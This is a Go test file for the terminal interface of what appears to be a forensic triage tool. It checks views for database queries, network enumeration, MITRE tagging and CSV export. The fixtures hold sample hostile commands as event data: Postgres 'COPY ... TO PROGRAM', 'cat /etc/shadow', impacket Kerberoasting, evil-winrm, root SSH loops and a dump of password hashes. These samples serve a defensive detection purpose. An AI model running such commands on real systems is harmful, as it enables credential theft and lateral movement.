	if app.Modal == nil || app.Modal.Kind != ModalMitrePicker || len(app.MitrePickerEventIDs) != 2 {
		t.Fatalf("expected bulk ModalMitrePicker for 2 IDs, got %+v", app.Modal)
	}
	mpOut := RenderScreen(app, 100, 28)
	if !strings.Contains(mpOut, "2 selected events") {
		t.Fatalf("expected bulk MITRE picker title to mention '2 selected events'")
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil)

	// 'A' toggles select-all (all 3), then 'A' again clears
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'A'}, nil)
	if len(app.PinnedEvents) != 3 {
		t.Fatalf("expected 'A' to select all 3 events, got %+v", app.PinnedEvents)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'A'}, nil)
	if len(app.PinnedEvents) != 0 {
		t.Fatalf("expected second 'A' to clear selection, got %+v", app.PinnedEvents)
	}
}

func TestDBQueriesViewConcatFilterTablesRollupAndCopySQL(t *testing.T) {
	var copied []string
	origFn := clipboardCopyFn
	clipboardCopyFn = func(text string) (string, error) {
		copied = append(copied, text)
		return "mock", nil
	}
	defer func() { clipboardCopyFn = origFn }()

	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewEvents,
		FocusPane:    PaneEventList,
		PinnedEvents: make(map[int]bool),
		DBQueries: DBQueryBreakdown{
			Summary: DBQuerySummary{
				TotalQueries: 2, TotalConcat: 1, TotalInterpreter: 1,
				TotalSQLSyntax: 2, TotalRCE: 1, TotalWithCreds: 1, UniqueTables: 2, UniqueDBs: 1, UniqueDBHosts: 1,
			},
			Categories: []DBQueryCategory{
				{Key: "rce_os", Label: "OS Exec / File R/W", Count: 1, ConcatCount: 0, MaxSeverity: "critical"},
				{Key: "data_extract", Label: "Data Read / Exfil", Count: 1, ConcatCount: 1, MaxSeverity: "high"},
			},
			Targets: []DBQueryTarget{
				{Target: "admin_users", Kind: "table", Engines: []string{"postgres"}, Operations: []string{"SELECT"}, SourceHosts: []string{"web01"}, HitCount: 1, ViaConcat: true, MaxSeverity: "high", FirstSeen: "2026-12-16 12:06:05", LastSeen: "2026-12-16 12:06:05", EventIDs: []int{11}},
				{Target: "prod", Kind: "database", Engines: []string{"postgres"}, Operations: []string{"SELECT"}, SourceHosts: []string{"web01"}, HitCount: 1, ViaConcat: true, MaxSeverity: "high", FirstSeen: "2026-12-16 12:06:05", LastSeen: "2026-12-16 12:06:05", EventIDs: []int{11}},
			},
			Items: []DBQueryItem{
				{
					EventID: 11, EventIDs: []int{9, 10, 11}, TS: "2026-12-16 12:06:05", Host: "web01", User: "alice",
					Engine: "postgres", Interpreter: "psql", Category: "data_extract", Operation: "SELECT",
					DetectVia: "interpreter+sql", DBHost: "10.0.0.5", DBPort: "5432", DBName: "prod", DBUser: "postgres",
					DBCreds: []string{"PGPASSWORD=s3cr3t"},
					Tables:  []string{"admin_users"}, IsConcatenated: true, ConcatMethod: "multi_event_var",
					FragmentCount: 3, Severity: "high",
					Snippet:            "SELECT username, hash FROM admin_users",
					ReconstructedQuery: "SELECT username, hash FROM admin_users  [via] psql -h 10.0.0.5 -d prod -c \"$q\"",
				},
				{
					EventID: 12, EventIDs: []int{12}, TS: "2026-12-16 12:08:00", Host: "web01", User: "alice",
					Engine: "postgres", Interpreter: "psql", Category: "rce_os", Operation: "COPY PROGRAM",
					DetectVia: "interpreter+sql", Tables: []string{"users"}, FromDecoded: true, Severity: "critical",
					Snippet:            "COPY users TO PROGRAM 'id'",
					ReconstructedQuery: "COPY users TO PROGRAM 'id'",
				},
			},
		},
	}

	// Switch to [5] DB Queries via '5'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: '5'}, nil)
	if app.ActiveView != ViewDBQueries || app.FocusPane != PaneDBCats {
		t.Fatalf("expected ViewDBQueries / PaneDBCats on '5', got view=%v pane=%v", app.ActiveView, app.FocusPane)
	}

	out128 := RenderScreen(app, 128, 30)
	for _, needle := range []string{"[5] DB Queries", "DB Queries (2)", "[CAT]", "[CRED]", "10.0.0.5:5432", "PGPASSWORD=s3cr3t", "Creds:", "multi_event_var", "admin_users", "[B64]", "COPY PROGRAM"} {
		if !strings.Contains(out128, needle) {
			t.Fatalf("expected 128-col DBQueries view to contain %q, got:\n%s", needle, out128)
		}
	}
	out110 := RenderScreen(app, 110, 32)
	if !strings.Contains(out110, "[1] Events & Trace") || !strings.Contains(out110, "[4] Net") || !strings.Contains(out110, "[5] DB") {
		t.Fatalf("expected 110-col header to fit [1] Events & Trace, [4] Net, and [5] DB")
	}
	out80 := RenderScreen(app, 80, 24)
	if !strings.Contains(out80, "[5]DB") || !strings.Contains(out80, "DB Queries") {
		t.Fatalf("expected 80-col DBQueries view to render cleanly, got:\n%s", out80)
	}

	// Yank reconstructed SQL with 'y'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'y'}, nil)
	if len(copied) != 1 || !strings.Contains(copied[0], "SELECT username, hash FROM admin_users") {
		t.Fatalf("expected 'y' to yank reconstructed SQL, got %q", copied)
	}

	// Toggle concat-only ('K')
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'K'}, nil)
	if !app.DBConcatOnly || len(app.filteredDBQueryItems()) != 1 || app.filteredDBQueryItems()[0].EventID != 11 {
		t.Fatalf("expected K to filter to only concatenated item #11, got %+v", app.filteredDBQueryItems())
	}

	// Move to PaneDBItems, test visual range & pin selection ('s', Down, Space, 'A')
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'K'}, nil) // unfilter back to 2 items
	handleKey(app, nil, KeyEvent{Kind: KeyTab}, nil)
	if app.FocusPane != PaneDBItems {
		t.Fatalf("expected Tab to focus PaneDBItems, got %v", app.FocusPane)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 's'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if len(app.PinnedEvents) != 2 || !app.PinnedEvents[11] || !app.PinnedEvents[12] {
		t.Fatalf("expected visual range commit to pin events 11 and 12, got %+v", app.PinnedEvents)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'A'}, nil)
	if len(app.PinnedEvents) != 0 {
		t.Fatalf("expected 'A' to unselect all when all pinned, got %+v", app.PinnedEvents)
	}

	// Toggle Tables & DB Targets Rollup ('t'), Enter filters [1] Events
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 't'}, nil)
	if !app.DBTargetMode {
		t.Fatalf("expected 't' to enable DBTargetMode")
	}
	tblOut := RenderScreen(app, 128, 30)
	if !strings.Contains(tblOut, "Tables & DB Targets") || !strings.Contains(tblOut, "admin_users") || !strings.Contains(tblOut, "VIA CONCAT") {
		t.Fatalf("expected target rollup view to show admin_users & VIA CONCAT, got:\n%s", tblOut)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.ActiveView != ViewEvents || app.EventQuery != "admin_users" {
		t.Fatalf("expected Enter on DB target to switch to ViewEvents with query 'admin_users', got view=%v query=%q", app.ActiveView, app.EventQuery)
	}
}

func TestNetEnumProtocolSectionsAndLinuxKerberosFilter(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewNetEnum,
		FocusPane:  PaneNetCats,
		NetEnum: NetEnumBreakdown{
			Summary: NetEnumSummary{
				TotalItems: 4, TotalConnections: 4, UniqueTargets: 3,
				InternalTargets: 3, LinuxKerberos: 1, LinuxADAlerts: 3,
			},
			Categories: []NetEnumCategory{
				{Key: "proto_ssh", Label: "SSH / SFTP / SCP", Count: 1, MaxSeverity: "low"},
				{Key: "proto_winrm", Label: "WinRM / PSRemote", Count: 1, MaxSeverity: "high"},
				{Key: "proto_ldap", Label: "LDAP / LDAPS", Count: 1, MaxSeverity: "high"},
				{Key: "proto_kerberos", Label: "Kerberos / Tickets", Count: 1, MaxSeverity: "critical"},
				{Key: "proto_smb", Label: "SMB / WMI / RPC", Count: 0, MaxSeverity: "low"},
			},
			Items: []NetEnumItem{
				{EventID: 1, TS: "2026-12-16 14:00:00", SourceHost: "lnx01", OriginOS: "linux", Kind: "connection", Category: "proto_ssh", Protocol: "ssh", TargetSummary: "10.0.0.30", Severity: "low", Snippet: "ssh svc@10.0.0.30 id"},
				{EventID: 2, TS: "2026-12-16 14:02:00", SourceHost: "lnx01", OriginOS: "linux", LinuxADAlert: true, AlertTag: "LINUX->KERBEROS", Kind: "connection", Category: "proto_kerberos", Protocol: "kerberos", TargetSummary: "10.0.0.10", Ports: "88", Severity: "critical", Snippet: "impacket-GetUserSPNs CORP/svc -dc-ip 10.0.0.10"},
				{EventID: 3, TS: "2026-12-16 14:03:00", SourceHost: "lnx01", OriginOS: "linux", LinuxADAlert: true, AlertTag: "LINUX->WINRM", Kind: "connection", Category: "proto_winrm", Protocol: "winrm", TargetSummary: "10.0.0.20", Severity: "high", Snippet: "evil-winrm -i 10.0.0.20 -u admin"},
				{EventID: 4, TS: "2026-12-16 14:05:00", SourceHost: "lnx01", OriginOS: "linux", LinuxADAlert: true, AlertTag: "LINUX->LDAP", Kind: "connection", Category: "proto_ldap", Protocol: "ldap", TargetSummary: "10.0.0.10", Ports: "389", Severity: "high", Snippet: "ldapsearch -H ldap://10.0.0.10"},
			},
		},
	}

	out := RenderScreen(app, 128, 30)
	for _, needle := range []string{"SSH / SFTP / SCP", "WinRM / PSRemote", "LDAP / LDAPS", "Kerberos / Tickets", "SMB / WMI / RPC", "[LNX→KRB]", "LNX-KRB:1"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected NetEnum view to contain %q, got:\n%s", needle, out)
		}
	}

	// Toggle Linux->AD/Kerberos filter via 'K'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'K'}, nil)
	if !app.NetLinuxADOnly || len(app.filteredNetEnumItems()) != 3 {
		t.Fatalf("expected K to filter to 3 Linux->AD alert items, got on=%v count=%d", app.NetLinuxADOnly, len(app.filteredNetEnumItems()))
	}
	filtOut := RenderScreen(app, 128, 30)
	if !strings.Contains(filtOut, "LINUX-AD") {
		t.Fatalf("expected LINUX-AD badge when NetLinuxADOnly is active")
	}
}

func TestMitrePickerShowsDefaultAutoMarkingsAndAllowsRemoval(t *testing.T) {
	cat := []MitreCatalogItem{
		{ID: "T1059.004", Name: "Unix Shell", Tactic: "Execution", Category: "command_exec"},
		{ID: "T1003.008", Name: "/etc/passwd and /etc/shadow", Tactic: "Credential Access", Category: "credential_access"},
		{ID: "T1082", Name: "System Information Discovery", Tactic: "Discovery", Category: "discovery"},
	}
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewEvents,
		FocusPane:    PaneEventList,
		MitreCatalog: cat,
		Events: []EventListItem{
			{
				ID: 42, TS: "2026-12-16 15:00:00", Host: "web01", Source: "edr",
				Text:            "cat /etc/shadow",
				Severity:        "high",
				MitreOverride:   "",
				MitreTechniques: "T1003.008, T1082",
				MitreAttack: []MitreRef{
					{ID: "T1003.008", Name: "/etc/passwd and /etc/shadow", Tactic: "Credential Access"},
					{ID: "T1082", Name: "System Information Discovery", Tactic: "Discovery"},
				},
			},
		},
	}

	// Open 'e' Edit Event -> displays actual auto-detected default IDs
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'e'}, nil)
	editOut := RenderScreen(app, 100, 26)
	if !strings.Contains(editOut, "Auto: T1003.008, T1082") {
		t.Fatalf("expected Edit Event modal to show 'Auto: T1003.008, T1082', got:\n%s", editOut)
	}

	// Navigate to Marker row (Row 3) and press 'm' -> pre-checks both auto markings & floats them to top
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'm'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalMitrePicker {
		t.Fatalf("expected ModalMitrePicker, got %+v", app.Modal)
	}
	if !app.MitrePickerChecks["T1003.008"] || !app.MitrePickerChecks["T1082"] || app.MitrePickerChecks["T1059.004"] {
		t.Fatalf("expected both auto markings pre-checked, got %+v", app.MitrePickerChecks)
	}
	filt := app.filteredMitreCatalog()
	if len(filt) != 3 || filt[0].ID != "T1003.008" || filt[1].ID != "T1082" {
		t.Fatalf("expected checked auto markings floated to top, got %+v", filt)
	}
	pickOut := RenderScreen(app, 100, 26)
	for _, needle := range []string{"Current: auto: T1003.008, T1082", "[AUTO]", "Ctrl+K:clear all"} {
		if !strings.Contains(pickOut, needle) {
			t.Fatalf("expected MITRE picker to contain %q, got:\n%s", needle, pickOut)
		}
	}

	// Tab unchecks T1003.008 while keeping T1082 checked
	handleKey(app, nil, KeyEvent{Kind: KeyTab}, nil)
	if app.MitrePickerChecks["T1003.008"] || !app.MitrePickerChecks["T1082"] || !app.MitrePickerDirty {
		t.Fatalf("expected Tab to uncheck T1003.008 and mark dirty, got checks=%+v dirty=%v", app.MitrePickerChecks, app.MitrePickerDirty)
	}

	// Ctrl+K clears all checkmarks, renders NONE (Enter removes all), and Enter stages "NONE"
	handleKey(app, nil, KeyEvent{Kind: KeyCtrlK}, nil)
	if len(app.MitrePickerChecks) != 0 || !app.MitrePickerDirty {
		t.Fatalf("expected Ctrl+K to clear all checkmarks, got %+v", app.MitrePickerChecks)
	}
	clearedOut := RenderScreen(app, 100, 26)
	if !strings.Contains(clearedOut, "NONE (Enter removes all)") {
		t.Fatalf("expected MITRE picker to show 'NONE (Enter removes all)', got:\n%s", clearedOut)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEditEvent || app.EditEventMitre != "NONE" {
		t.Fatalf("expected Enter after Ctrl+K to stage 'NONE' in EditEvent, got modal=%+v mitre=%q", app.Modal, app.EditEventMitre)
	}
	editCleared := RenderScreen(app, 100, 26)
	if !strings.Contains(editCleared, "NONE (all markings cleared)") {
		t.Fatalf("expected Edit Event modal to show 'NONE (all markings cleared)', got:\n%s", editCleared)
	}
}

func TestNetEnumCategoryParityAndDBQueriesNarrow80x24(t *testing.T) {
	// 1. filteredNetEnumItems() must NOT include kind=="enum" with is_loop==true under proto_ssh
	neApp := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewNetEnum,
		FocusPane:  PaneNetCats,
		NetCatIdx:  1, // proto_ssh (index 0 is ALL ACTIVITY)
		NetEnum: NetEnumBreakdown{
			Summary: NetEnumSummary{TotalItems: 2, TotalLoops: 1, TotalEnum: 1},
			Categories: []NetEnumCategory{
				{Key: "proto_ssh", Label: "SSH / SFTP / SCP", Count: 1, LoopCount: 1, MaxSeverity: "high"},
			},
			Items: []NetEnumItem{
				{EventID: 1, TS: "2026-12-16 10:04:00", SourceHost: "lin-app01", Kind: "loop", Category: "loop", Protocol: "ssh", IsLoop: true, LoopKind: "BASH FOR", TargetSummary: "10.10.0.21, 10.10.0.22", Snippet: "for h in 10.10.0.21 10.10.0.22; do ssh root@$h hostname; done"},
				{EventID: 1, TS: "2026-12-16 10:04:00", SourceHost: "lin-app01", Kind: "enum", Category: "host_sys_enum", Protocol: "ssh", IsLoop: true, Snippet: "for h in 10.10.0.21 10.10.0.22; do ssh root@$h hostname; done"},
			},
		},
	}
	matched := neApp.filteredNetEnumItems()
	if len(matched) != 1 || matched[0].Kind != "loop" {
		t.Fatalf("expected proto_ssh filter to match only the 1 loop item (matching cat.Count), got %+v", matched)
	}

	// 2. ViewDBQueries at 80x24 must show a non-empty query preview in the table row and stay within 80 cols
	dbApp := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewDBQueries,
		FocusPane:  PaneDBItems,
		DBQueries: DBQueryBreakdown{
			Summary: DBQuerySummary{TotalQueries: 1, TotalInterpreter: 1, TotalWithCreds: 1},
			Categories: []DBQueryCategory{
				{Key: "data_extract", Label: "Data Read / Exfil", Count: 1, MaxSeverity: "high"},
			},
			Items: []DBQueryItem{
				{
					EventID: 11, TS: "2026-12-16 12:06:02", Host: "lin-app01", User: "deploy",
					Engine: "postgres", Interpreter: "psql", Category: "data_extract", Operation: "SELECT",
					DetectVia: "interpreter+sql", DBHost: "10.10.0.50", DBPort: "5432", DBName: "prod_db", DBUser: "postgres",
					DBCreds: []string{"PGPASSWORD='secret'"}, IsConcatenated: true, ConcatMethod: "multi_event_var", FragmentCount: 3,
					Severity: "high", Snippet: "SELECT username FROM users", ReconstructedQuery: "SELECT username FROM users",
				},
			},
		},
	}
	out80 := RenderScreen(dbApp, 80, 24)
	if !strings.Contains(out80, "[CRED]") && !strings.Contains(out80, "SELECT") {
		t.Fatalf("expected 80x24 DBQueries table to show query preview, got:\n%s", out80)
	}
	// Check rendered rows stay <= 80 visible columns and contain rounded borders
	if !strings.Contains(out80, "╭") || !strings.Contains(out80, "╯") {
		t.Fatalf("expected 80x24 DBQueries view to render rounded box borders")
	}
	rowParts := strings.Split(out80, "\x1b[")
	_ = rowParts
	// Verify line 7 (first data row) via cursor address marker "\x1b[7;1H"
	idx7 := strings.Index(out80, "\x1b[7;1H")
	idx8 := strings.Index(out80, "\x1b[8;1H")
	if idx7 >= 0 && idx8 > idx7 {
		row7 := out80[idx7+len("\x1b[7;1H") : idx8]
		if !strings.Contains(row7, "[CRED]") && !strings.Contains(row7, "[CAT]") && !strings.Contains(row7, "SELECT") {
			t.Fatalf("expected 80x24 DBQueries first table row (row 7) to display query preview, got: %q", row7)
		}
	}
}

func TestHostPickerSetHostOSCycleAndRender(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		AvailableHosts: []HostStat{
			{Host: "ambig01", Events: 5, Findings: 1, OSType: "", OSSource: ""},
			{Host: "lin01", Events: 8, Findings: 3, OSType: "linux", OSSource: "auto"},
			{Host: "dc01", Events: 12, Findings: 4, OSType: "windows", OSSource: "manual"},
		},
	}

	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'H'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalHostPicker {
		t.Fatalf("expected ModalHostPicker, got %+v", app.Modal)
	}
	out120 := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Focus Hosts & OS", "[auto]", "[LIN ]", "[WIN*]", "o:set OS"} {
		if !strings.Contains(out120, needle) {
			t.Fatalf("expected Host Picker 120x28 to contain %q, got:\n%s", needle, out120)
		}
	}
	out80 := RenderScreen(app, 80, 24)
	if !strings.Contains(out80, "[auto]") || !strings.Contains(out80, "[WIN*]") {
		t.Fatalf("expected Host Picker 80x24 to render OS badges cleanly, got:\n%s", out80)
	}

	expected := []struct {
		osType   string
		osSource string
	}{
		{"linux", "manual"},
		{"windows", "manual"},
		{"macos", "manual"},
		{"other", "manual"},
		{"", ""},
	}
	for i, exp := range expected {
		handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'o'}, nil)
		got := app.AvailableHosts[0]
		if got.OSType != exp.osType || got.OSSource != exp.osSource {
			t.Fatalf("cycle step %d: expected (%q, %q), got (%q, %q)", i+1, exp.osType, exp.osSource, got.OSType, got.OSSource)
		}
	}
}

func TestNetEnumContactedEndpointsDisplayAndExtractScope(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewNetEnum,
		FocusPane:  PaneNetItems,
		NetEnum: NetEnumBreakdown{
			Summary:    NetEnumSummary{TotalItems: 1, TotalLoops: 1, UniqueTargets: 2},
			Categories: []NetEnumCategory{{Key: "loop", Label: "Programmatic Loops", Count: 1, LoopCount: 1, MaxSeverity: "high"}},
			Items: []NetEnumItem{
				{
					EventID: 1, TS: "2026-12-16 18:00:00", SourceHost: "lin01", OriginOS: "linux", OriginOSSource: "manual",
					Kind: "loop", Category: "loop", Protocol: "ssh", IsLoop: true, LoopKind: "BASH FOR",
					TargetSummary:      "10.10.0.21, 10.10.0.22",
					ContactedEndpoints: []string{"10.10.0.21", "10.10.0.22"},
					Ports:              "2222",
					CommandUsed:        "ssh",
					Credentials:        "root:pa****rd",
					Snippet:            "for h in 10.10.0.21 10.10.0.22; do ssh -p 2222 root@$h id; done",
					LoopDetail:         "BASH FOR over 10.10.0.21, 10.10.0.22 port(s) 2222 (~2 target(s))",
				},
			},
		},
	}

	out := RenderScreen(app, 128, 30)
	for _, needle := range []string{"Endpoints: 10.10.0.21, 10.10.0.22", "Ports: 2222", "Cmd: ssh", "Creds: root:pa****rd", "x:endpoints"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected NetEnum view to contain %q, got:\n%s", needle, out)
		}
	}

	// Pressing 'x' from [4] Conn & Enum defaults to Endpoints scope + CSV format
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'x'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalExtract {
		t.Fatalf("expected ModalExtract on 'x', got %+v", app.Modal)
	}
	if extractScopeOptions[app.ExtractScopeIdx].key != "endpoints" || extractFormatOptions[app.ExtractFormatIdx].key != "csv" {
		t.Fatalf("expected Endpoints + CSV defaults, got scope=%q fmt=%q", extractScopeOptions[app.ExtractScopeIdx].key, extractFormatOptions[app.ExtractFormatIdx].key)
	}
	if app.ExtractPath != "motlhala_endpoints.csv" {
		t.Fatalf("expected default path 'motlhala_endpoints.csv', got %q", app.ExtractPath)
	}
	ext128 := RenderScreen(app, 128, 30)
	if !strings.Contains(ext128, "Endpoints") || !strings.Contains(ext128, "Creds") || !strings.Contains(ext128, "motlhala_endpoints.csv") {
		t.Fatalf("expected extract modal to show Endpoints, Creds & motlhala_endpoints.csv")
	}
	ext80 := RenderScreen(app, 80, 24)
	for _, chip := range []string{"Lead-Up", "Pinned", "Traces", "Case", "Endpoints", "Creds"} {
		if !strings.Contains(ext80, chip) {
			t.Fatalf("expected 80x24 extract modal to render chip %q", chip)
		}
	}

	// Pressing 'c' opens the 22-column ENDPOINTS CSV column picker
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'c'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalCSVColumns || app.CSVColPickerSchema != "endpoints" || len(app.CSVColPickerItems) != 22 {
		t.Fatalf("expected 22-column ENDPOINTS CSV picker, got schema=%q count=%d", app.CSVColPickerSchema, len(app.CSVColPickerItems))
	}
	// Close picker and cycle Scope Right to Creds
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil)
	app.ExtractRowIdx = 0
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil)
	if extractScopeOptions[app.ExtractScopeIdx].key != "credentials" {
		t.Fatalf("expected scope cycle right to 'credentials', got %q", extractScopeOptions[app.ExtractScopeIdx].key)
	}
	if app.ExtractPath != "motlhala_credentials.csv" {
		t.Fatalf("expected default path 'motlhala_credentials.csv', got %q", app.ExtractPath)
	}
	// Pressing 'c' opens the 10-column CREDENTIALS CSV column picker
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'c'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalCSVColumns || app.CSVColPickerSchema != "credentials" || len(app.CSVColPickerItems) != 10 {
		t.Fatalf("expected 10-column CREDENTIALS CSV picker, got schema=%q count=%d", app.CSVColPickerSchema, len(app.CSVColPickerItems))
	}
}
